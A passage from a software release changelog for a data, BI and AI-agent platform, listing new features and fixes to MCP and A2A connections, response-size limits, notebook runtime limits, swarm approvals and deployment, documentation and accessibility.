  Value format gains **Whole** (25,207,936). Dashboards gain a
  **Handwritten** font. The BI docs walk through a bike-share dashboard on the
  lakehouse, with generated data from `scripts/buildBikeShareSample.mjs`.

- **Every setting, in the app** (R485). Docs → Self-hosting → All settings lists
  every environment variable the server reads, with what each does, generated
  from `.env.example` so the two cannot drift; a filter finds one by name or
  purpose, and the docs search finds each name. `.env.example` gained the 80
  settings it was missing, among them the ECS sandbox backend's, the Kubernetes
  placement and Spark driver settings, the upload, prep, data-quality and
  dataset-version caps, and the ML explanation and serving limits. The docs check
  now also fails when the server reads a variable `.env.example` does not name
  (a short list of names the app sets for itself is exempt, each with its
  reason): the old checks proved that what the docs said was true, and could not
  see what they left out.
- **The AWS deploys, in the app** (R485). Self-hosting → AWS covers the three
  Terraform targets, the sizes and their cost, an apply from start to sign-in,
  HTTPS, day two, and the local rehearsal. Install & deploy now says how to run a
  published release (`AGENTSWARMS_VERSION`, signed images, `cosign verify`), the
  Kubernetes page starts with the Helm chart and runs a release instead of asking
  for pushed images, and Operations describes upgrading and rolling back a
  release, and `EARLY_HEADERS_AFTER_MS` behind CloudFront.
- **Rehearse the AWS deploys locally, on AWS Emulator** (R484).
  `bash deploy/aws/emulator/run.sh <ecs|vm|eks> <plan|apply|destroy> <dir>`
  applies a copy of a Terraform root against the emulator in Docker: an emulated
  account, nothing sent to AWS, nothing billed. `ecs` applied all 169 resources,
  `vm` 139 and `eks` its 96 AWS ones (not the Helm releases). Where the emulator
  differs from AWS the copy bends, never the roots; docs/deploy/AWS.md lists each
  difference, two of them open emulator issues (aws/aws-emulator#46, #56).

### Fixed

- **What a server you named sends back has a size** (R674).
  Connectors, catalog crawlers, knowledge-base sources, connection tests,
  the web page fetcher and the HTTP node all read a server's answer whole,
  however much it sent. A server that never stopped sending could grow
  the app's memory until it failed for everyone on the instance. Each
  read now stops at a size and says so:
  - 128 MB for an app or warehouse connector;
  - 64 MB for a catalog, storage listing or Git host;
  - 32 MB for a web page or source document;
  - 16 MB for a connection test.

  A sample asked for with a byte range takes only those bytes, even
  when a server sends everything. The MCP reader's limit now holds
  while it reads; it used to compare a JSON answer only after reading
  all of it. The web page fetcher's timer now runs until the page is
  read; it used to stop before the read.

- **An agent can start an n8n workflow** (R673). The n8n tool asked
  n8n's API for an endpoint the API does not have, so every run failed
  with n8n's 404. n8n's API cannot start a workflow with input. The tool
  now reads the workflow and calls its Webhook trigger, the way anything
  outside n8n starts one. The workflow must be active, and its Webhook
  must take POST (or GET), have a fixed path and ask for no credentials.
  When one cannot be started, the agent is told why. The Integrations
  guide describes the setup.
- **A new MCP server is not called connected until it has been checked**
  (R672). It was saved as connected the moment it was added, so during
  its first check, which can take up to two minutes, it read _Active_,
  was counted in the header and could be called by agents. Its button
  meanwhile read a greyed **Disconnect**, where the guide says
  _Connecting…_. It now reads _Disconnected_ and _Connecting…_ until
  the check answers.
- **The A2A proxy reads a remote agent's replies with a size and a time
  limit** (R671). It read every reply whole and kept it in memory, and
  its two agent-card reads and its refusal read stopped their timers
  before reading. A server named in an A2A node could therefore send a
  card or an error that never ended, and this instance kept reading and
  keeping it while the caller stayed connected. Now:
  - an agent card is refused past 256 KB and gives up at 10 seconds,
    body included;
  - a refusal quotes the first 400 characters under the node's Timeout;
  - an answer that is not streamed may be up to 16 MB, and past that the
    node says to turn on **Stream responses**.

  The node's guide lists the paths discovery tries and these limits.

- **An MCP server card keeps the reason its last check failed** (R670).
  A check on a server that has to start can run for nearly two minutes,
  and when it failed the reason was shown only in a toast that closed
  after a few seconds, leaving the card at _Error_. The card now reads
  _Last try: …_ under its status until the next check, and drops it once
  a check succeeds. Reloading the page clears it.
- **A failed scheduled sync reaches your Slack, Teams, Discord or webhook
  channel** (R669). Scheduled syncs of knowledge-base sources, SaaS sources
  and Data Catalog crawls wrote their alerts to the notification bell only,
  so a channel connected to hear about failures never heard of these, while
  every other alert under the bell was posted to it. They now go the same
  way. The Integrations guide lists what reaches a channel, and describes
  the webhook field as the secret picker it is and its button, **Send test &
  save**: a channel that fails the test is saved switched off.
- **The Integrations guide states the default for private addresses**
  (R669). It said connector endpoints on private or loopback addresses are
  refused unless the deployment allows them. They are allowed unless the
  operator sets `BLOCK_PRIVATE_NETWORK_FETCH`; only link-local addresses,
  cloud instance metadata included, are always refused. The guide also no
  longer says apps such as Jira connect only through MCP or n8n: 18 connect
  natively under Apps.
- **The Web search tab says whose key it holds** (R668). It said its
  Firecrawl key powers web search and browsing "for every agent on this
  instance", and the Integrations guide called it workspace-wide. It is the
  key of whoever saved it, used for agents running as them; everyone sets
  their own, and an operator who wants one for everybody sets
  `FIRECRAWL_API_KEY`. The tab also said browsing is unavailable without a
  key, while it falls back to the built-in reader. The guide names the
  field by what it is now, a secret picker, and its button, **Validate &
  Save**.
- **Connecting an MCP server shows that it is waiting, and says why it
  failed** (R667). Found on 8080 right after a rebuild, when the server
  had to start first:
  - **Connect** and **Refresh** looked idle for the whole check, up to
    105 seconds, and a second click started a second check. Now both are
    greyed out while it runs, the one pressed reads _Connecting…_ or
    _Refreshing…_, and a line under them says a server that has to start
    can take a minute or two.
  - The check waited 12 seconds for the tool list, so a server that had
    just started and was slow over its first list failed with _The
    operation was aborted due to timeout_. A Refresh a minute later
    answered in under 4 seconds. It now waits as long as this instance's
    endpoint does (65 seconds against the endpoint's 60).
  - _Probe failed:_ names the request and the wait (_tools/list → no answer
    within 65s_), and a refusal carries the server's own reason
    (_initialize → HTTP 503: The MCP server did not finish starting within
    90s…_).
  - The card's _last tried_ time moves; it stayed at _0s ago_.
  - MCP Builder's Deploy tab no longer promises a start of about half a
    minute to a server with **Extra packages**: they install on every
    start, and one with two of them did not start within 90 seconds.
  - On an ETL pipeline, **Fit view** shows the whole pipeline in a narrow
    window. It stopped at React Flow's default zoom floor and cut a
    six-column pipeline at both edges beside the step inspector.
- **MCP endpoint sessions end** (R666). A session an outside client opens
  on a Builder server's public endpoint was kept forever, unless the client
  ended it itself, and it was still honoured after the server's container
  had stopped. Now a session ends after a day unused, or as soon as the
  container it was opened on has stopped. The next call with its id gets a
  404, the MCP specification's signal to open a new session. A step of the
  scheduler, every minute, deletes the sessions that are over. The MCP guide
  says when a session ends.
- **MCP servers do what their page and guide say** (R665). Found by
  reading the MCP guide against the code:
  - **Disconnect** now stops agents. It changed the card's badge and
    nothing else: agents could still list and call the server. A call
    naming a disconnected server is refused and says where to switch it
    back on.
  - A Builder server that is not public answers every call with the 404 an
    unknown address gets, as its page promised. A missing or wrong key used
    to get a 401, which showed the server existed.
  - A server whose tool list comes back as an error is marked _error_. It
    used to read connected with no tools, with the error in a green toast.
  - An `sse://` address is called as `https://` by agents too, as the
    connection check already did. Agents refused it, so a server shown as
    connected failed every call. Only Streamable HTTP is supported, and the
    Add dialog now says so.
  - The **Idle timeout** box saves once, when you leave it or press Enter.
    It saved on every keystroke, so typing 30 over 15 saved 3 first, and
    it could not be emptied.
  - The MCP guide is corrected throughout. With no server ticked an agent
    may call any connected server, and private networks are allowed unless
    an operator blocks them. The key check uses `initialize`; the old
    `tools/list` example could not work without a session. The status
    table gains its missing rows, an agent waits 15 seconds for a tool, and
    the SDK advice now matches the image.
- **A pipeline's Target button stays reachable in a narrow window** (R664).
  With a node selected in an 800px window, the canvas's **Code** button
  sat on top of **Target**, so no target could be added. **Code** and
  **Eject to code** now drop to a second row when the canvas is too narrow
  for both. The amber note under a graph that does not compile no longer
  covers the canvas's **Fit view** button.
- **Try it labels each class's bar with the class name** (R663). A
  classifier's answer named the class as it is, _(unknown)_, while that
  class's probability bar read _*unknown*_, the name cleaned for its
  `proba_` column. The bars now read the class names the version was
  trained on. The ML predictions guide says how a class becomes a column
  name, for anyone querying a scored table.
- **The Workbench names the table the Catalog opened** (R662). After
  **Query in Workbench** on a local table, the badge beside **SQL editor**
  still named the sample table (saas_sales) while the query read another.
  That badge is the table a metric saved from the BI agent is filed under,
  so such a metric went to the wrong table. The badge now names the table
  the query reads.
- **A dashboard filter says which charts it narrows** (R661). A filter
  narrows only the charts whose data has its column, and nothing said so:
  picking Region = Europe on the Global Health Outcomes sample changed none
  of the charts on screen, which looked like a filter that did nothing. Now
  a filter's chip says how many of the page's charts it narrows and names
  the others (_Narrows 2 of the 5 charts on this page. Not these, which
  have no Region column: …_), and while something is picked, each chart it
  skips reads **Not filtered by Region**, with the reason on hover; on a
  card too narrow for the words it is a small icon, so the chart keeps its
  title. A click
  that filters the other charts does the same. A chart the picks leave with
  no rows now reads _No rows match the filters picked_, where it used to say
  _No data snapshot — run or refresh this widget_, which sent people to
  refresh a chart that was fine. In the editor, on shared links and in
  embeds.
- **A pipeline's SaaS target says where its connections come from** (R660).
  With no HubSpot or Salesforce connected, the target's **Connection** list
  opened empty and nothing said why. It now says to connect one under
  **Integrations → Apps**.
- **A model's Try it shows its answer however long the sandbox takes**
  (R659). Each prediction runs in a fresh sandbox, and the first one after
  the app restarts starts it cold: 2 minutes 35 seconds on a test install.
  Try it stopped waiting at 90 seconds, showed "Still scoring" in red as if
  something had failed, and never showed the answer, which the run's line
  under **Score a whole table** does not show either. The card now keeps
  waiting on the same run, says "Still scoring: the sandbox is starting",
  and shows the answer when it lands. The card's own hint and the docs now
  say the first prediction after a restart can take a few minutes.
- **A query the Data Catalog opens in the Workbench is recorded** (R658).
  **Query in Workbench** in a dataset's drawer opens the Workbench and runs
  `SELECT * … LIMIT 10`. The first time in a visit, that run left no line in
  **Recent queries**, no `dataset.query` audit event and no entry in the
  query log: the Workbench starts the query the moment it opens, before it
  had read who was signed in, and each of the three quietly skipped a run
  with no user. They now ask for the signed-in user directly. Recent queries
  also says "1 row" for one row, not "1 rows".
- **The Data Catalog's drawer closes when it opens the Workbench** (R657).
  **Query in Workbench** switched to the Workbench and ran the query, but
  the drawer stayed open on top of it, covering the editor and the results
  until you closed it by hand.
- **The Data Catalog's drawer shows all of its text** (R656). Clicking a
  dataset in the catalog opens a drawer with what uses it, its checks, its
  versions and its columns. When a dashboard or flow that uses the dataset
  had a long description, that one line set the width of everything in the
  drawer, so every paragraph under it was cut off at the right edge, the
  label saying what kind of thing uses it was hidden, and so was the
  columns table's Sample column. The drawer's text now wraps to its width.
  In the Lakehouse's **Shares** dialog, the share name's label no longer
  breaks over two lines in a narrow window. A model's **Try it** form
  started a number on its training median as the arithmetic left it, so a
  field could open on 429.00880000000006; it now opens on 429.0088. The
  Semantic Layer's query runner showed a sum the same way (EMEA's sales read
  1043887.0149999963); its results now read 1043887.015.
- **The SQL editor keeps its width on a narrow window** (R590). The
  Workbench (Data Catalog → Workbench) has three columns: the Database
  explorer, the SQL editor with its results, and the BI agent and SQL chat
  panel. Both side panels had fixed widths and the editor took what was left,
  so at 1024×768 with the app menu open it was 96px wide: the source picker
  read "Loc", the header "SQL ed", and the example query wrapped one word per
  line until you found "Hide BI agent and SQL chat". A side panel now sits
  beside the editor only while the editor keeps at least 20rem. When there
  isn't room, the BI agent panel starts closed and the **BI agent** button
  opens it over the editor; it closes with its own button or Escape, and a
  chat in it carries on where it was. The explorer can now be folded to a
  slim rail at any width, which also makes room for the BI agent beside the
  editor on a 1024px window with the app menu folded. On a window too narrow
  even for the explorer, it starts folded and opens over the editor too.
  What you chose on a wide window is kept: a panel closed because the window
  was narrow is not saved as closed. At 1280px and wider the Workbench is
  laid out exactly as before.
- **Workflows and the Lakehouse keep their main tool in a narrow window**
  (R655). Below 1024px the Workflows page stacked its three columns inside
  a fixed-height page and the graph took the shortfall: 0px tall at an
  800px window, a toolbar with no graph under it. The page now scrolls
  there and the graph keeps a height of its own. The Lakehouse hid its
  object explorer below 1024px with nothing to bring it back, so a table
  could not be opened, browsed or dropped; a **Tables** button now opens it
  over the working pane, and opening a table closes it.
- **A training run's time budget is held to the Admin limit** (R654). The
  one place every training path pins a version's settings held the rows to
  the operator's Training rows and passed the time budget through, so the
  wizard, a retrain, a schedule or the ML API could ask for any number of
  minutes while Admin → Developer runtime said the wizard could only lower
  it. A longer budget is now held to the limit, and the version records the
  budget it ran with.
- **`SPARK_PROVIDER` reaches the Spark engine, and the admin page shows the
  server's Spark values** (R653). The settings row the first runtime migration
  creates had `spark_provider` as NOT NULL with a `static` default, so the
  variable was never read: installs from `scripts/setup-k8s.sh`, which set
  it to `k8s`, ran the shared-endpoint provider with no endpoint, and the
  engine picker said Spark was unavailable. Migration `20261217000000` lets
  the column be empty, meaning "not chosen on the page", and clears it where
  it was still `static` with no endpoint saved beside it. A Kubernetes choice
  or a saved endpoint is kept. On Admin → Developer runtime the Spark
  Connect URL box was empty, with "Leave it empty and the engine picker says
  Spark is unavailable" under it, while `SPARK_CONNECT_URL` ran every Compose
  pipeline. It now says what the server sets, as do the provider and image
  fields. The four cluster sizes show the environment's values, where they
  come from, and a Reset. Apply the migration with
  `npx supabase db push --remote`.
- **An A2A node waits as long as its Timeout says** (R652). The server proxy
  between the canvas and the remote agent stopped every call at 60 seconds,
  under the node's own default of 240: a remote agent slower than a minute
  failed as "This operation was aborted" whatever the node's Timeout said,
  and a streamed answer was cut at 60 seconds while it was still arriving.
  The proxy now waits as long as the node's Timeout, for the whole answer,
  drops the remote call when the run is stopped, and says "The remote agent
  did not answer within N s, the node's Timeout" when it runs out.
- **A gateway call whose model fails after a slow start says so** (R651). With
  `EARLY_HEADERS_AFTER_MS` set (an AWS install with no domain sets 45 s), a
  chat turn not ready in time is answered at once and its failure arrives
  later inside the stream. The AI gateway read that failure as nothing: a
  caller got an empty answer marked finished, a streamed call was audited as
  a success, and the key's fallback chain never ran. A collected call now
  falls back down the chain, or answers the failure in OpenAI's shape and its
  own code; a streamed one ends with an error chunk and is audited as an
  error with the reason. Also: a conversation over the chat limits answered
  502, which OpenAI SDKs retry by themselves, and now answers 400; a spent
  budget is never retried on another model; `agent:<name>` no longer treats
  `_` and `%` as wildcards; the Create a gateway key dialog says which limit a
  value breaks instead of showing a raw validation error; and Admin's Gateway
  fallback chain shows the chain the server's settings give while none is
  saved.
- **A kernel that started and could not be reached is stopped** (R650). When
  a notebook's kernel start failed after the server had made a session (the
  gateway gave up creating the kernel, the connection timed out), the page
  started a new session on the next run and left the first running, holding
  a container and one of the owner's session slots until the idle reaper
  took it half an hour later. The page now stops the session it gave up on.
- **A notebook error reads as text** (R649). IPython colours a traceback with
  terminal escape codes, and the gateway passed them to the page, which
  showed them: `[31m---…[39m` around every frame of every error. The gateway
  now strips them from errors and printed output.
- **A workflow's notebook step keeps to the session limits** (R648). It started
  a sandbox after asking only whether the owner may use the runtime; it now
  fails, saying why, when the owner or the instance is at its session limit,
  as the workspace and published runs do.
- **Admin → Developer runtime says when the server's settings decide** (R647).
  `.env.example` ships `NOTEBOOK_RUNTIME_ENABLED=""`, every installer copies
  it, and Compose passes the empty value through; it read as "off", so on a
  fresh install _Enable server runtime_ could never turn the runtime on. An
  empty value is now no setting. _Backend_ and _Kernel image_ were saved and
  ignored wherever the server's variable is set (Compose always sets the
  image); each field now says when that is so, and _Run preflight_ checks the
  backend in force. The _Allow runtime pip install_ switch, which nothing
  read, is gone, and the allowlist says what is always allowed. The running
  guide documents the Runtime, Sandboxes and Access tabs field by field.
- **The cell timeout an admin sets is the one cells keep** (R645). Admin →
  Developer runtime → _Cell timeout_ was saved and never enforced: the
  notebook gateway, which interrupts a cell, read only
  `NOTEBOOK_CELL_TIMEOUT_SECONDS`, and Compose always passed it (120 when
  unset). The gateway now reads the saved value when a notebook connects (at
  most every 30 s); the variable, when an operator sets it, still wins, and
  the field then says so. The timeout message names the limit.
- **A notebook's `run_swarm` waits as long as the run may take** (R646). It
  gave up after 120 s while a swarm run may take 10 minutes
  (`SWARM_RUN_TIMEOUT_MS`), so a longer run failed the cell with a bare
  timeout and kept running, and spending; running the cell again started a
  second run. The platform passes its run budget into the kernel and the
  helper waits for it, a timeout says the run may still be going and where
  to find it, and a failed run's error ends with its id. The running guide
  gains the session limits, the helper's parameters and the reaper's real
  schedule.
- **A published notebook keeps to the runtime's session limits** (R644).
  `POST /api/notebook/run` started a new sandbox on every call, never asking
  the owner's _Max sessions / user_ or the instance's _Max sessions (total)_,
  so a leaked notebook key or a retry loop could start as many as it called.
  It now answers `429` (`user_limit` or `at_capacity`) before anything starts,
  as the Developer workspace does. A run is tied to its key when it is
  created, so polling straight after a `202` no longer finds nothing. The
  publishing guide lists every answer of the run and status calls.
- **An API caller never gets an approval's draft as its answer** (R643). With
  Reject approvals off, a synchronous call to a swarm that parked at an
  approval step answered 200 with the text waiting for approval as `output`,
  and a retry with the same Idempotency-Key replayed it. It now answers 202
  with `status: suspended`, the run id and no output, as the Deploy dialog
  already said. The async callback for a parked run has an empty `output` and
  the event `swarm.run.suspended`. The API guide lists every status code with
  its body, the callback body field by field, and what Reject approvals on and
  off do; it no longer promises a callback after the decision, which nothing
  sends. The Budgets guide no longer says a swarm API key cap is enforced:
  nothing counts spend against the key yet.
- **A link to a swarm run says when the run is gone** (R642). An
  evaluation result outlives its run, and **Open trace** led to a page that
  said only "Run not found." once the run was removed. The result now says
  "This case's trace is no longer kept." instead of offering the link, and the
  run page says why a run can be missing, with a link back to all runs. Swarm
  Traces no longer says runs are deleted after 30 days: they are kept until an
  admin sets a trace retention window.
- **A schedule says when it runs** (R641). The Deploy dialog's schedule list
  said "every 1440 min" for a schedule made as Daily; it now says "daily". A
  run that parked at an approval was coloured green like a success; it now
  reads "parked at an approval" in amber. The Running and deploying guide
  lists every field of the API key and schedule forms with their defaults,
  and says when a schedule runs:
  - within a minute of Add;
  - then each wait counted from when the last run finished, so Daily is not
    a time of day;
  - with Reject approvals off, every interval parks another run.
- **A batch evaluation never leaves an approval behind** (R640). With the
  New eval run dialog's "Auto-reject approval nodes" switch off, a case whose
  swarm reached an approval step still ended as an error, and its run was left
  parked with a request in Pending approvals that no decision could bring back
  into the evaluation. The switch is gone: a case stops at an approval step
  with an error that names it. That error no longer tells a workflow step, an
  evaluation or a notebook to turn off a "Reject approvals" switch they do not
  have. Each result now opens its trace instead of copying an id to look for,
  and a CSV import of more than 500 rows says how many it left out. The guide's
  Batch evaluations section now has the steps and every field of the dialog.
- **A swarm run says what started it** (R639). A run on the server is listed
  under the swarm's name and what started it, but there were only two words
  for five ways in. A workflow's swarm step was listed as "(schedule)", and a
  batch evaluation or a notebook's run_swarm as "(api)", as if an API key had
  called it. They now read "(workflow)", "(evaluation)" and "(notebook)". The
  Running and deploying guide says how to tell the runs apart.
- **An embedded agent or swarm node keeps its skills** (R638). An embed
  answered with the agent's prompt, knowledge base and guardrails but none of
  its skills, so a playbook it followed in Agent Chat was dropped on your
  website. The embed now puts the agent's skills, or a node's own, in front of
  its prompt, in full, since an embed runs no tools to load one later. The
  embedding guide said an embed runs the agent's tools; it runs none, and a
  swarm stops at a Tool, HTTP request or Retrieve node. The guide now says so.

- **A deployed swarm step keeps its sources and its reasoning** (R637). A step
  run by a workflow, a schedule or an API key showed an empty RAG tab and no
  thinking, while the same node run on the canvas kept the knowledge-base
  passages it was given and the model's reasoning. Both are now kept, sealed,
  whoever starts the run. With `PERSIST_PROMPT_BODIES=false` a step keeps only
  where each passage came from, its document and collection, never its text;
  the canvas used to keep the text. The workflow palette's Swarm tile no longer
  says a swarm must be published.

- **An embedded swarm runs what you published, node settings included**
  (R636). The page an embedded swarm runs in was served the published graph,
  but each node's call took its prompt, model, knowledge base and guardrails
  from the draft on your canvas. An unpublished edit reached visitors at
  once, and deleting a node on the canvas broke the embed with "Swarm node
  not found". Each call now reads the node from the published graph, as the
  page does; a swarm never published still runs its draft.

- **A judge scores the same way on the canvas and deployed** (R635). An
  Evaluate or Extract node with no temperature of its own ran at 0.1 on the
  canvas, but at 0.4 in a deployed run, a swarm eval and an embedded swarm,
  and the inspector's slider said 0.40 for both. One rule now sets it
  everywhere: the node's own value, or 0.1 for Evaluate and Extract and 0.4
  for every other node. The slider shows the value the node runs at.

- **A deployed agent node searches its knowledge base, and keeps its skills**
  (R634). A run started by an API key or a schedule never sent an agent
  node's knowledge base, re-ranker or skills, so a node that answered from its
  collection on the canvas answered from the model's memory once deployed. It
  now sends all three, and the search covers only collections the swarm's
  owner may read. A deployed Evaluate node now gets its custom instructions
  for the judge, as on the canvas; swarm evals run on the same engine.
  Separately, any agent with both skills and a knowledge base lost its skills
  on every turn, in Agent Chat too: adding the knowledge base's sources rebuilt
  the prompt without them. The Swarm nodes guide now says what a deployed run
  sends a node, and its two differences: no memory, and only the tools that
  can run with nobody signed in.

- **A node's Timeout and Retries hold once the swarm is deployed** (R633).
  Only the canvas read a node's Timeout: a run started by an API key or a
  schedule gave each model call whatever was left of its ten-minute run
  limit, so a node set to 30 seconds while testing could hang for ten
  minutes once deployed. Both now take the limit from one rule, each retry
  with a fresh one, and an imported value is held to the inspector's 600
  seconds. The canvas's remote-agent (A2A) call ignored the Timeout too.
  Deployed runs also skipped the Retries of function and Execute Swarm
  nodes, which the canvas honours. The Swarm nodes guide lists every node
  with Error handling and says it applies to both.

- **A request whose run stopped waiting is withdrawn** (R632). A swarm run
  started on the canvas waits for its approval in the tab that started it.
  When it stopped waiting with nobody having decided (its timeout ran out,
  or it was stopped or cancelled), its request stayed in every approver's
  Pending approvals. A yes given there afterwards was recorded and nothing
  ran; after a timeout or a closed tab, nothing said so. The run now withdraws the request as it ends, and
  cancelling a run from Recent runs withdraws its requests too, which is the
  way to end a run whose tab was closed while it waited. A decision that
  lands just as the timeout runs out still counts. Deciding a request that
  is no longer waiting says that someone decided it first or its run ended,
  rather than only "decided elsewhere". The Swarm nodes guide says where a
  run waits and what ends the wait, and the Deploying section explains the
  Reject approvals switch on keys and schedules.

- **Pending approvals is the inbox icon, not the bell** (R631). The email a
  swarm's approvers get told them to "check the approvals bell in the top
  bar". The headless-run setting, the approval node's note on approvers and
  the approval durability template's tour said the same. The bell in the top
  bar is notifications, and a swarm's approval never reaches it: approvals
  wait under Pending approvals, the inbox icon to the bell's left. An
  approver who followed the email opened the bell and found nothing waiting,
  while the run waited on them. Each of these now names Pending approvals
  and says where it is, and so do R630's tours, tutorial and Quickstart
  step, which had repeated the mistake.

- **The approval tutorial says what a rejection does** (R630). "Run a swarm
  that asks before it acts" said the run carries on whether you approve or
  reject; a rejected approval ends the run with nothing sent. Its sample
  question asked for a refund, which Support Copilot's router sends to a
  person with no draft, while the next step said to read the drafted reply.
  It now asks a billing question the account assistant drafts. The
  Quickstart's first step had the same router wrong: its refund question
  stops at Human approval rather than being refused, and the page now says
  so, and how to reject the request it files. The template tours sent people
  to "the Approvals inbox" and "the run panel on the right": the inbox is
  called Pending approvals, and the run panel sits at the bottom of the
  canvas.

- **Picked rows, steps and tabs say which is current** (R629). R627's check
  read a button's `variant`; sixty-four buttons showed what was chosen with a
  class instead, so a screen reader could not tell: the picked row in lists
  that open details beside them (agent versions, ML experiments, evaluation
  datasets and runs, an ontology's elements, SQL models, workflow runs, MCP
  tools), Catalog's source filter, the ML Models page's task filter,
  Analytics' date presets, a new ML model's goal, target and task, ETL's
  mode and templates, a monitor's kind, BI's workspace and folder filters,
  colour and accent swatches, chart types and date grain. They say pressed;
  wizard steps, a shared dashboard's page tabs and a chart's drill-down
  trail say which is current; a semantic model's detail toggles say whether
  they are open. An ontology's problem list says Problem or Suggestion on
  each row, and an embed key's signed-viewers button says when they are
  required. The check now reads classes as well as variants.

- **Hints send you to pages that exist** (R628). An agent's SQL query tool,
  with no tables yet, said "Upload a CSV in Data & SQL Agents", a page the
  menu has not had since it became the Data Catalog. The tool told the model
  the same, so agents passed it on. The BI editor's AI pane, its Ontology
  tab, Generate dashboard, Generate report with AI, the BI home page, the
  warehouse list and the SaaS sources tab said "Data & SQL" too; three
  knowledge hints said "the Knowledge page". They name the Data Catalog
  (Workbench, Upload data) and the Knowledge Base now, and Ctrl+K finds the
  Data Catalog by its old name. A new check reads every page name the app
  shows against the menu. The Data Catalog's Catalog / Workbench switch says
  which view is open. The Quickstart walks the real upload and ticks the
  table under Allowed tables, since with nothing ticked the SQL tool reads
  every table and connection.

- **A choice says which is chosen, and chips work from the keyboard** (R627).
  Twenty-four buttons showed what was chosen by colour alone, so a screen
  reader could not tell: the lakehouse's Blank / Scramble masking and
  Define columns / Import dataset, a dashboard picture's From URL / Upload and
  Contain / Cover, the BI date presets, a deployment's Mirror only / Send real
  traffic, single sign-on's metadata URL / XML, Catalog's personal-data and
  certified filters, Traces' notebooks filter, a budget's alert presets and
  others. Each now says it is pressed; Agent Chat's inspector and a swarm
  tour's case studies say whether they are open. Thirteen chips with a click
  handler were not buttons at all and could not be reached from the keyboard:
  the model registry's filters, the model picker's kind and provider filters,
  an agent's suggested models, a semantic model's Metrics and Dimensions
  chips, the Explore dialog's narrowing, Agent Chat's model override, and a
  saved metric on the Data Catalog's BI agent tab. They are buttons now.
  The keyboard check had passed those pages because it never looked at that
  kind of element; it does now, and a new check fails any button whose look
  follows a condition it does not say.
- **Twelve picture-only buttons say what they do** (R626). In IAM's Add user
  dialog the button beside Generate, which copies the temporary password, was
  read out as just "button", and the two ways of adding someone (Invite by
  email, Set a password) changed colour without saying which was chosen. The
  check that every picture-only button has a name missed buttons whose picture
  changes, such as a copy icon that turns into a tick; it now looks inside that
  choice and found eleven more: the Send buttons of the three embeds, the BI
  tab's and SQL page's Ask, Prompt Compare's Send, Create workspace, and the
  copy buttons for a new API key and webhook secret, the Teams messaging
  endpoint, single sign-on and SCIM settings, and an MCP server's public URL
  and new key. Each now says what it does; the mode buttons say which is on.
- **A picture too big for a report says so** (R625). Choosing a picture over
  about 1 MB in the report designer did nothing at all: the file box showed
  the file's name and the block stayed empty, with no word why. It now says,
  for example, _photo.jpg is 2.3 MB; a report keeps a picture of up to about 1
  MB. Make it smaller, or give its https address instead._, and empties the
  box; a file the browser cannot read says that too. Found writing the
  guide's field list for the Picture block, which the Paginated reports guide
  now has for every block's settings, the Page panel, a parameter's card and
  the schedule form; Generate with AI is written step by step by the dialog's
  own labels.
- **A report parameter's Default box has a name** (R624). In the report
  designer it was read out as an unnamed control, since the card hides the
  parameter's label there and that label was its name; it is now _Default for
  Region_, with an id of its own instead of the one the box above the page
  uses. Found by a sweep of the page on a real install. A parameter left
  without a label also gave its box above the page no name; that box now
  takes the parameter's name. The guide's Parameters section lists every
  field on a parameter's card, including that a Number chosen there takes
  whole numbers from 0 to 1,000,000, so a larger identifier needs Text.
- **A report's list parameter starts empty, and a count of 2,098 orders reads
  2,098** (R623). Both found running the paginated report tutorial on a real
  install.
  - **List parameters.** Choosing **List** filled the options box with a
    made-up option `A`, so its example never showed and what you typed joined
    onto it: `EMEA | Europe, Middle East and Africa` became `AEMEA`, the
    default, and every query for the region found nothing, while the page
    still printed the right label. A new list now starts empty with the example
    showing, and saving refuses a list with no options.
  - **Numbers in reports.** A report's Fields and Table blocks took any column
    whose values were all whole numbers from 1,000 to 9,999 for years, so a
    fields block's one row printed _Orders 2098_ beside _Units 16,033_. A
    report now reads a year as every other table does (R567): by its name
    (`year`, `fiscal_year`, `season` and the like) as well as its values. The
    preview and the PDF share the rule.
  - **Docs.** Paginated reports opens with a tutorial, one report for any
    region, run end to end on 6 December 2026: a list parameter whose label the
    page prints and whose value the query reads, totals for EMEA, a customer
    table across three pages with its header on each, and numbers that wait for
    a run while the heading already names the new region. The docs home lists
    thirteen tutorials.
  - **Account docs.** Before you begin says how to reach the Account page
    (Settings, Account, then _Change email or delete your account_) and that
    an email change needs mail set up. Every setting is described from the
    page itself, including that saving a first and last name replaces the
    display name. The page's budget summary was wrong: the monthly cap is
    your own, and refuses calls only where `ENFORCE_BUDGET_CAP` is set, and
    per-agent limits are stored, not enforced.
- **Every button and link on a row says which row** (R621). Lists drew the
  same "Open", "Revoke", "Restore" or "Delete" on every row, so a screen
  reader's list of links read "Open, Open, Open" and speech control, told
  "click Revoke", could not tell which key. 190 of them, across keys,
  versions, documents, runs, approvals, notebook cells and analyst steps, now
  name their row after the words you see: "Revoke Nightly export key",
  "Restore version 3", "Move cell 2 up", "Run cell 2", "Sync now" or
  "Approve" followed by what is synced or approved. The words on the button still come
  first, so speech control matches them. A row's "⋯" and "More" menu buttons
  name their row too; the items inside need not, since only that row's menu
  is open. A test fails on a new one, including a button whose words change
  with page state ("Syncing…" on the one row being synced, "Sync now" on
  every other).
- **The Graph tab names the model that builds a graph** (R620). A knowledge
  base's Graph tab said extraction used a hardcoded `google/gemini-2.5-flash`
  through a built-in gateway. The build has used the instance's default model
  for a long time, on your own connection to its provider when you have one,
  and refuses a default that is not on an OpenAI-compatible provider. The tab
  now says so, and the indexing guide lists it under Before you begin.
  - Twenty-four more guides open with Before you begin, each checked against
    the code: paginated reports, interactive dashboards, choosing visuals, ML
    operations, running pipelines, operating pipelines, knowledge base
    indexing, sharing and recipes, lakehouse tables, security and sharing,
    the semantic layer's trust checks, worked example and practice, ontology
    modelling and its first hour, swarm patterns and nodes, Runs, the
    assistant, Models & providers, Kubernetes and running a self-hosted
    instance. Among what they say: a report block keeps 500 rows; a Delta
    Sharing recipient must reach the address you opened the app at; only
    warehouse widgets in direct query take a shared viewer's filters; Suggest
    a fix calls no model.
  - Checking them against the code found three pages describing what is not
    there. The semantic model worked example sent readers to an "agent
    catalogue view"; what an agent reads is each field's Agent details on
    the Fields tab, and a step the model compiled wears its badge in AI
    Analyst. The Models page said the AI Model Catalog hides models from
    pickers, records costs and sets the default for new agents; it is a
    reference to search and copy ids from, and the default model is set
    under Admin → Developer runtime. Operations listed six things to watch
    when scaling out under "five".
  - Six links pointed at a section on the same page that had moved to a
    sibling page when the larger guides were split (the row cap, fiscal
    calendars, trust checks among them), and went nowhere. They link to the
    page that holds them now, and the docs check fails such a link.
- **Every form field says what it is** (R619). 749 text boxes, lists,
  switches, checkboxes and sliders across the app had no name a screen reader
